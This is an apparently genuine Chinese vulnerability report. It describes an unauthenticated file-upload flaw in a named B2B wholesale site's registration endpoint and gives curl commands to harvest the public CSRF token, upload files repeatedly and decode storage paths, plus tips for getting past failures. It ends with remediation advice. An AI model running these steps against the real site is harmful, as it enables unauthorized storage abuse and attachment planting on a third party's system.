# hcb2bpin.com /wholesale/register/upload 匿名可写（注册附件上传端点漏鉴权）

## 一、结论

B2B 批发平台的会员注册流程把「注册附件收集器」暴露为独立上传端点：

```
POST /wholesale/register/upload?_token=<页面 csrf-token>&type=<registrations_agreement|master_services_agreement>
Content-Type: multipart/form-data   (file=@xxx.pdf;type=application/pdf)
```

服务端只校验 **页面公开可取** 的 CSRF `_token` 与 MIME/后缀，**不校验身份、不校验是否存在待提交的注册会话、不校验配额**。因此零 Cookie / 零 Authorization / 零身份者可以无限次向目标存储写入 PDF，并拿到服务端生成的落盘 path（base64 编码）。

## 二、前置条件

- 目标 443 可达（本环境必须经指定出口代理；直连该 vhost 得 `nginx 403 / 146B`，属本环境的假阴性来源，不是端点不存在）。
- 任意 PDF 一枚（自造即可）。
- curl 8.x。`-F` 的 `type=application/pdf` 必须显式给。
- 不需要账号、不需要登录、不需要邮箱。

## 三、复现步骤

### 0) 正控：端点归属注册流程、CSRF token 匿名可取

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
T=https://hcb2bpin.com
curl -sk -A "$UA" -c cj.txt "$T/wholesale/register" -o register.html -w '%{http_code} %{size_download}\n'
```

期望：`200 / 33935B`。页面内联 Vue 里可见：

```js
uploadUrl = "https://hcb2bpin.com/wholesale/register/upload"
accept    = 'image/png,image/jpeg,.pdf'
token     = <页面 meta csrf-token>
// beforeUpload() 注释明示：uploadUrl 需拼 '?_token=' + token + "&type=" + ...
```

取 token：

```bash
TOKEN=$(grep -o 'csrf-token" content="[^"]*' register.html | sed 's/.*content="//')
```

### 1) 主判据：匿名上传成功并回服务端生成的 path

```bash
curl -sk -b cj.txt -H "X-CSRF-TOKEN: $TOKEN" \
  -F "file=@agr.pdf;type=application/pdf" \
  "$T/wholesale/register/upload?_token=$TOKEN&type=registrations_agreement" \
  -w '\n%{http_code}\n'
```

期望：

```
HTTP 200
{"type":"registrations_agreement","path":"<base64>","code":0,"msg":"上传成功"}
```

解码：

```bash
echo '<path>' | base64 -d
# 2026-11-11/registrations_agreement_<32 随机字符>.pdf
```

### 2) 第二处同缺陷：type 决定子目录前缀

```bash
curl -sk -b cj.txt -H "X-CSRF-TOKEN: $TOKEN" \
  -F "file=@agr2.pdf;type=application/pdf" \
  "$T/wholesale/register/upload?_token=$TOKEN&type=master_services_agreement"
```

期望：`200 {"type":"master_services_agreement","path":"<base64>","code":0,"msg":"上传成功"}`，解码为
`<yyyy-mm-dd>/master_services_agreement_<32 随机字符>.pdf`。

⇒ 同一 handler 被两个注册协议附件（服务协议 / 主服务协议）复用，非单点缺陷。

## 四、判据（三条同时成立）

1. **正控**：`GET /wholesale/register` → 200 且页面含 `uploadUrl=/wholesale/register/upload` 与 `csrf-token`（证明这是真实注册流程端点，不是随手造的路由）。
2. **主判据**：零 Cookie 的 multipart POST → 200、`code=0`、`msg=上传成功`，且响应带 `path`。
3. **落盘可验**：`path` base64 解码后为「当日日期目录 / 固定业务前缀 / 32 位随机名 .pdf」，说明服务端真按自己的命名规则写了文件。

## 五、边界（务必如实标注，别升格）

- **后缀白名单挡脚本**：`.php` / `.phtml` / `.html` → `500`；`.svg` → `422 Invalid mime type`。故「能写不能执行」。
- **文件名与目录不可控**：由服务端生成（固定前缀 + 32 随机字符，按当日日期分目录），无路径穿越落点，不能覆盖既有文件。
- **无去重/无配额观测**：每次上传都得到新的 32 随机名，未见配额或频率限制提示 → 可无限投放，构成存储滥用/配额消耗。
- **未取得的**：任何账号、会话、订单、兑换凭证；未证明文件可被下载或被业务解析（本环境未验证回读通道）。
- 因此定 **medium**：真实危害是匿名文件投放 / 存储配额消耗 / 后续社工附件载体，而非 RCE 或数据读取。

## 六、失败时的常见原因

| 现象 | 原因与处理 |
|---|---|
| `403` + 正文 146B（`nginx`） | 该 vhost 直连被拦（本环境经 `http://127.0.0.1:17890` 才通）；换出口代理/解析方式，别判成端点不存在 |
| `419` / `422` CSRF 相关 | `_token` 未带，或 query 的 `_token` 与 `X-CSRF-TOKEN` 头不是同一个值，或 Cookie 会话与 token 不配对（先 GET 注册页拿同一会话的 token） |
| `500` | 后缀不在白名单（`.php` / `.phtml` / `.html` 均 500），换回 `.pdf` |
| `422 Invalid mime type` | MIME 不被接收（如 `image/svg+xml`）；`-F` 里显式 `type=application/pdf` |
| `200` 但 `code!=0` | `type` 参数拼错（必须是 `registrations_agreement` / `master_services_agreement`） |
| `200` 但无 `path` | 打错端点（例如主站前端 SPA 兜底返回 index.html），以响应体积和 JSON 结构双判 |

## 七、修复建议

该端点应绑定「一次进行中的注册会话」：校验会话内 pending 注册单 + 一次性 token + 每会话/每 IP 配额，且在服务端二次验证 MIME 与真实文件头；对未完成注册流程的 token 一律 401，而非把「页面公开的 CSRF token」当作唯一门槛。